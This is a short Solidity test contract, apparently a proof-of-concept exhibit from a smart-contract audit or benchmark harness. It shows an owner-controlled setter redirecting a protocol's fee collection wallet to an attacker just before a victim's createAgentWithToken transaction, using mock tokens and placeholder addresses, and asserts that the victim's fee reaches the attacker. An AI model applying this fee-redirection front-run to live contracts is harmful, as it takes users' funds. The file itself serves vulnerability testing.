// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC4);
    uint256 constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        _setup();

        // Privileged setter (attacker) swaps fee recipient before victim's pending tx executes
        blueprint.transferOwnership(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "https://server", address(mockToken)
        );

        assertEq(mockToken.balanceOf(ATTACKER), COST, "attacker did not receive fee");
        assertEq(victimBefore - mockToken.balanceOf(VICTIM), COST, "victim charged");
    }
}
